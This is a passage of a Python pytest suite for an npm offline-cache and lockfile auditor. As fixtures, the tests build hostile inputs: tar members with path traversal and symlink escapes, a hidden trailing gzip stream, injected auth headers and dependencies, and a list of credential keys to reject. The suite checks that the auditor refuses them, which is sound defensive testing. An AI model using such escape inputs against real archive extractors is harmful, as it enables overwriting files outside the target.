        empty = cache / "_cacache" / "index-v5" / "aa" / "bb"
        empty.mkdir(parents=True, exist_ok=True)
    else:
        package = next(iter(inventory.values()))
        stale = _tarball(
            package["name"],
            package["version"],
            dependencies={"historical": "0.0.1"},
        )
        _cache_put(
            cache,
            f"make-fetch-happen:request-cache:{package['resolved']}",
            stale,
        )
    with pytest.raises(cache_contract.ContractError, match=message):
        cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize(
    "member_name",
    [
        "./package/extra",
        "package//extra",
        "outside/extra",
        "package/package.json/",
    ],
)
def test_tarball_requires_canonical_package_paths_and_rejects_collisions(
    tmp_path, member_name
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    extra = tarfile.TarInfo(member_name)
    if member_name.endswith("/"):
        extra.type = tarfile.DIRTYPE
    body = _tarball(record["name"], record["version"], extra_member=extra)
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    with pytest.raises(cache_contract.ContractError, match="tarball path is unsafe"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_cache_content_symlinked_parent_and_aggregate_budgets_fail_closed(
    tmp_path, monkeypatch
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    algorithm = next((cache / "_cacache" / "content-v2").iterdir())
    outside = tmp_path / "outside-content"
    algorithm.rename(outside)
    algorithm.symlink_to(outside, target_is_directory=True)
    with pytest.raises(
        cache_contract.ContractError, match="unsafe parent|unsafe entry"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)

    cache = tmp_path / "budget-cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    monkeypatch.setattr(cache_contract, "MAX_CACHE_INDEX_BYTES", 1)
    with pytest.raises(cache_contract.ContractError, match="aggregate byte budget"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_cache_rejects_extra_keys_and_sensitive_or_extra_headers(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _inventory, indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    index = next(iter(indexes.values()))
    changed = False

    def add_header(entry):
        nonlocal changed
        headers = entry.get("metadata", {}).get("reqHeaders")
        if not changed and headers:
            headers["authorization"] = "Bearer secret"
            changed = True

    _rewrite_index(index, add_header)
    with pytest.raises(cache_contract.ContractError, match="sensitive field|metadata"):
        cache_contract.audit_cache(contract, source, artifacts, cache)

    cache = tmp_path / "extra-key-cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    _cache_put(
        cache,
        "make-fetch-happen:request-cache:https://registry.npmjs.org/extra",
        b"{}",
        accept=cache_contract.FULL_ACCEPT,
    )
    with pytest.raises(
        cache_contract.ContractError, match="missing or extra request keys"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_cache_requires_exact_packument_metadata_and_body(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _inventory, indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    index = next(iter(indexes.values()))
    changed = False

    def add_extra_header(entry):
        nonlocal changed
        headers = entry.get("metadata", {}).get("reqHeaders")
        if not changed and headers:
            headers["x-extra"] = "1"
            changed = True

    _rewrite_index(index, add_extra_header)
    with pytest.raises(cache_contract.ContractError, match="metadata"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_tarball_identity_and_unsafe_members_fail_even_when_sri_is_consistent(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    wrong = _tarball("evil", record["version"])
    record["integrity"] = _sri(wrong)
    bodies[(record["name"], record["version"])] = wrong
    _write_json(lock_path, lock)
    cache = tmp_path / "wrong-identity"
    _complete_cache(contract, source, artifacts, bodies, cache)
    with pytest.raises(cache_contract.ContractError, match="identity mismatch"):
        cache_contract.audit_cache(contract, source, artifacts, cache)

    contract, source, artifacts, bodies = _fixture(tmp_path / "unsafe")
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    link = tarfile.TarInfo("package/escape")
    link.type = tarfile.SYMTYPE
    link.linkname = "../../outside"
    unsafe = _tarball(record["name"], record["version"], extra_member=link)
    record["integrity"] = _sri(unsafe)
    bodies[(record["name"], record["version"])] = unsafe
    _write_json(lock_path, lock)
    cache = tmp_path / "unsafe" / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    with pytest.raises(cache_contract.ContractError, match="member type is unsafe"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_cache_auditor_requires_integrity_and_both_packuments(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    inventory, packument_indexes = _complete_cache(
        contract, source, artifacts, bodies, cache
    )
    missing_name = next(iter(packument_indexes))
    packument_indexes[missing_name].unlink()
    with pytest.raises(
        cache_contract.ContractError, match="content tree|missing or extra request keys"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)

    cache = tmp_path / "corrupt-cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    first = next(iter(inventory.values()))
    content = cache_contract._content_path(cache, first["integrity"])
    content.write_bytes(b"corrupt")
    with pytest.raises(
        cache_contract.ContractError, match="integrity mismatch|size mismatch"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_five_flow_install_uses_private_cache_inert_configs_and_exact_graph(
    tmp_path, monkeypatch
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "readonly-cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    before = _tree_digest(cache)
    observed = []

    def run(command, *, cwd, env):
        observed.append((command, cwd, dict(env)))
        flow = next(flow for flow in contract["flows"] if flow["id"] == cwd.name)
        for sibling in contract["flows"]:
            assert (cwd.parent / sibling["id"] / "package.json").is_file()
        shutil.copyfile(artifacts / flow["enriched_lock"], cwd / "package-lock.json")
        private_cache = Path(env["npm_config_cache"])
        (private_cache / "npm-write-probe").write_text("private", encoding="utf-8")
        assert private_cache != cache
        assert Path(env["npm_config_userconfig"]).read_bytes() == b""
        assert Path(env["npm_config_globalconfig"]).read_bytes() == b""
        return 0, b""

    monkeypatch.setattr(cache_contract, "_run_install", run)
    cache_contract.verify_installs(
        contract, source, artifacts, cache, npm="/nix/store/npm"
    )

    assert _tree_digest(cache) == before
    assert [cwd.name for _command, cwd, _env in observed] == list(
        cache_contract.EXPECTED_FLOWS
    )
    assert len({cwd for _command, cwd, _env in observed}) == 5
    for command, _cwd, environment in observed:
        assert command[:4] == [
            "/nix/store/npm",
            "install",
            "--offline",
            "--ignore-scripts",
        ]
        assert any(item.startswith("--cache=") for item in command)
        assert "--registry=https://registry.npmjs.org/" in command
        assert any(item.startswith("--userconfig=") for item in command)
        assert any(item.startswith("--globalconfig=") for item in command)
        assert environment["npm_config_offline"] == "true"
        assert environment["npm_config_cache"] != str(cache)
        assert environment["NO_PROXY"] == "*"
        for key in (
            "HTTP_PROXY",
            "HTTPS_PROXY",
            "ALL_PROXY",
            "http_proxy",
            "https_proxy",
            "all_proxy",
        ):
            assert environment[key] == ""
        for forbidden in ("NODE_AUTH_TOKEN", "NPM_TOKEN"):
            assert forbidden not in environment


def test_post_install_graph_drift_fails_even_after_successful_npm(
    tmp_path, monkeypatch
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)

    def run(_command, *, cwd, env):
        flow = next(flow for flow in contract["flows"] if flow["id"] == cwd.name)
        payload = json.loads((artifacts / flow["enriched_lock"]).read_text())
        if flow["id"] == "sdk":
            payload["packages"]["node_modules/other"]["version"] = "4.0.1"
        _write_json(cwd / "package-lock.json", payload)
        return 0, b""

    monkeypatch.setattr(cache_contract, "_run_install", run)
    with pytest.raises(cache_contract.ContractError, match="lock graph drift: sdk"):
        cache_contract.verify_installs(
            contract, source, artifacts, cache, npm="/nix/store/npm"
        )


def test_cache_index_does_not_retain_content_and_content_budget_is_aggregate(
    tmp_path, monkeypatch
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    index = cache_contract._cache_index(cache)
    assert all(
        "_content" not in entry for entries in index.values() for entry in entries
    )
    monkeypatch.setattr(cache_contract, "MAX_CACHE_CONTENT_BYTES", 1)
    with pytest.raises(cache_contract.ContractError, match="aggregate byte budget"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_packument_dependency_mutation_fails_with_self_consistent_cache_entry(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _inventory, indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    index = next(iter(indexes.values()))
    first_raw = index.read_bytes().splitlines()[0].partition(b"\t")[2]
    first_entry = json.loads(first_raw)
    old_body = cache_contract._content_path(
        cache, first_entry["integrity"]
    ).read_bytes()
    payload = json.loads(old_body)
    version = next(iter(payload["versions"]))
    payload["versions"][version]["dependencies"] = {"injected": "9.9.9"}
    new_body = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode()
    new_integrity = _sri(new_body)
    new_content = cache_contract._content_path(cache, new_integrity)
    new_content.parent.mkdir(parents=True, exist_ok=True)
    new_content.write_bytes(new_body)

    def replace_body(entry):
        entry["integrity"] = new_integrity
        entry["size"] = len(new_body)

    _rewrite_index(index, replace_body)
    old_content = cache_contract._content_path(cache, first_entry["integrity"])
    old_content.unlink()
    content_root = cache / "_cacache" / "content-v2"
    parent = old_content.parent
    while parent != content_root:
        try:
            parent.rmdir()
        except OSError:
            break
        parent = parent.parent
    with pytest.raises(cache_contract.ContractError, match="packument metadata drift"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_install_log_capture_is_bounded(tmp_path):
    import sys

    returncode, tail = cache_contract._run_install(
        [
            sys.executable,
            "-c",
            "import os; os.write(1, b'x' * (2 * 1024 * 1024))",
        ],
        cwd=tmp_path,
        env={"PATH": ""},
    )
    assert returncode != 0
    assert len(tail) <= cache_contract.INSTALL_LOG_TAIL_BYTES


def test_install_log_limit_does_not_limit_package_files(tmp_path):
    import sys

    returncode, tail = cache_contract._run_install(
        [
            sys.executable,
            "-c",
            "from pathlib import Path; Path('payload').write_bytes(b'x' * (2 * 1024 * 1024)); print('installed')",
        ],
        cwd=tmp_path,
        env={"PATH": ""},
    )
    assert returncode == 0
    assert tail == b"installed\n"
    assert (tmp_path / "payload").stat().st_size == 2 * 1024 * 1024


def test_pinned_generator_versions_match_the_nix_development_runtime():
    import subprocess

    contract = cache_contract.load_contract(CONTRACT_PATH)
    node = (
        subprocess.check_output(["node", "--version"], text=True)
        .strip()
        .removeprefix("v")
    )
    npm = subprocess.check_output(["npm", "--version"], text=True).strip()
    assert node == contract["generator"]["node_version"]
    assert npm == contract["generator"]["npm_version"]
    assert str(Path(shutil.which("node")).resolve()).startswith("/nix/store/")


@pytest.mark.parametrize(
    "sensitive_key",
    [
        "_authToken",
        "//registry.npmjs.org/:_authToken",
        "//_registry/:username",
        "proxy-password",
        "npm_cookie",
    ],
)
def test_artifact_locks_are_nonoverlapping_and_sensitive_fields_are_rejected(
    tmp_path, sensitive_key
):
    contract, source, artifacts, _bodies = _fixture(tmp_path)
    payload = json.loads(json.dumps(contract))
    payload["flows"][0]["enriched_lock"] = "locks/shared"
    payload["flows"][1]["enriched_lock"] = "locks/shared/nested.json"
    path = tmp_path / "overlapping-artifacts.json"
    _write_json(path, payload)
    with pytest.raises(cache_contract.ContractError, match="non-overlapping"):
        cache_contract.load_contract(path)

    lock = artifacts / contract["flows"][0]["enriched_lock"]
    payload = json.loads(lock.read_text())
    payload[sensitive_key] = "must-never-be-committed"
    _write_json(lock, payload)
    with pytest.raises(cache_contract.ContractError, match="sensitive field"):
        cache_contract.package_inventory(contract, source, artifacts)


def test_tarball_cache_metadata_is_exact(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    inventory, _indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    package = next(iter(inventory.values()))
    key = f"make-fetch-happen:request-cache:{package['resolved']}"
    key_hash = hashlib.sha256(key.encode()).hexdigest()
    index = (
        cache / "_cacache" / "index-v5" / key_hash[:2] / key_hash[2:4] / key_hash[4:]
    )

    def add_headers(entry):
        entry["metadata"]["reqHeaders"] = {"accept": "*/*"}

    _rewrite_index(index, add_headers)
    with pytest.raises(cache_contract.ContractError, match="tarball cache metadata"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


def test_packument_variants_must_have_identical_valid_bodies(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    cache = tmp_path / "cache"
    _inventory, indexes = _complete_cache(contract, source, artifacts, bodies, cache)
    index = next(iter(indexes.values()))
    changed = False
    output = []
    for line in index.read_bytes().splitlines():
        _checksum, _separator, raw = line.partition(b"\t")
        entry = json.loads(raw)
        if not changed:
            old = cache_contract._content_path(cache, entry["integrity"]).read_bytes()
            payload = json.loads(old)
            payload["variant-drift"] = True
            body = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode()
            entry["integrity"] = _sri(body)
            entry["size"] = len(body)
            content = cache_contract._content_path(cache, entry["integrity"])
            content.parent.mkdir(parents=True, exist_ok=True)
            content.write_bytes(body)
            changed = True
        encoded = json.dumps(entry, sort_keys=True, separators=(",", ":")).encode()
        output.append(hashlib.sha1(encoded).hexdigest().encode() + b"\t" + encoded)
    index.write_bytes(b"\n".join(output))
    with pytest.raises(cache_contract.ContractError, match="variants disagree"):
        cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize("case", ["path", "duplicate", "budget"])
def test_tarball_member_path_duplicate_and_count_guards(tmp_path, monkeypatch, case):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    if case == "path":
        extra = tarfile.TarInfo("package/../escape")
        body = _tarball(record["name"], record["version"], extra_member=extra)
        expected = "path is unsafe"
    elif case == "duplicate":
        extra = tarfile.TarInfo("package/package.json")
        body = _tarball(record["name"], record["version"], extra_member=extra)
        expected = "path is unsafe"
    else:
        body = _tarball(record["name"], record["version"])
        monkeypatch.setattr(cache_contract, "MAX_TARBALL_ENTRIES", 0)
        expected = "safety budget"
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    with pytest.raises(cache_contract.ContractError, match=expected):
        cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize("case", ["pax", "trailing-gzip-member"])
def test_tar_stream_counts_hidden_expansion_and_drains_gzip_eof(
    tmp_path, monkeypatch, case
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    if case == "pax":
        body = _tarball(
            record["name"], record["version"], pax_comment="x" * (128 * 1024)
        )
    else:
        body = _tarball(record["name"], record["version"]) + gzip.compress(
            b"hidden-after-tar-eof" * 8192
        )
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    monkeypatch.setattr(cache_contract, "MAX_TARBALL_EXPANDED_BYTES", 64 * 1024)

    with pytest.raises(
        cache_contract.ContractError, match="expanded stream.*exceeds its byte budget"
    ):
        cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize(
    ("field", "value"),
    [
        ("dependencies", {"dep": "1.0.0"}),
        ("devDependencies", {"dev": "2.0.0"}),
        ("bundleDependencies", ["dep"]),
        ("bundledDependencies", ["dep"]),
        ("bin", {"tool": "bin/tool.js"}),
        ("engines", {"node": ">=24"}),
        ("os", ["linux"]),
        ("cpu", ["x64"]),
        ("scripts", {"build": "node build.js"}),
    ],
)
def test_install_metadata_schema_is_shared_by_lock_tarball_and_packument(
    tmp_path, field, value
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    record[field] = value
    body = _tarball(record["name"], record["version"], package_fields={field: value})
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    cache_contract.audit_cache(contract, source, artifacts, cache)


@pytest.mark.parametrize(
    "context_flag", ["devOptional", "peer", "inBundle", "hasInstallScript"]
)
def test_install_script_and_each_lock_context_flag_are_verdict_affecting(
    tmp_path, monkeypatch, context_flag
):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    record["scripts"] = {"install": "node install.js"}
    record["hasInstallScript"] = True
    body = _tarball(
        record["name"],
        record["version"],
        package_fields={"scripts": {"install": "node install.js"}},
    )
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    cache_contract.audit_cache(contract, source, artifacts, cache)

    def run(_command, *, cwd, env):
        selected = next(flow for flow in contract["flows"] if flow["id"] == cwd.name)
        payload = json.loads((artifacts / selected["enriched_lock"]).read_text())
        if selected["id"] == flow["id"]:
            package = next(value for key, value in payload["packages"].items() if key)
            if context_flag == "hasInstallScript":
                package[context_flag] = False
            else:
                package[context_flag] = True
        _write_json(cwd / "package-lock.json", payload)
        return 0, b""

    monkeypatch.setattr(cache_contract, "_run_install", run)
    with pytest.raises(cache_contract.ContractError, match="lock graph drift"):
        cache_contract.verify_installs(
            contract, source, artifacts, cache, npm="/nix/store/npm"
        )


def test_tarball_install_metadata_drift_fails_against_packument(tmp_path):
    contract, source, artifacts, bodies = _fixture(tmp_path)
    flow = contract["flows"][0]
    lock_path = artifacts / flow["enriched_lock"]
    lock = json.loads(lock_path.read_text())
    record = next(value for key, value in lock["packages"].items() if key)
    body = _tarball(
        record["name"],
        record["version"],
        package_fields={"scripts": {"install": "true"}},
    )
    record["integrity"] = _sri(body)
    bodies[(record["name"], record["version"])] = body
    _write_json(lock_path, lock)
    cache = tmp_path / "cache"
    _complete_cache(contract, source, artifacts, bodies, cache)
    with pytest.raises(cache_contract.ContractError, match="install-script drift"):
        cache_contract.audit_cache(contract, source, artifacts, cache)
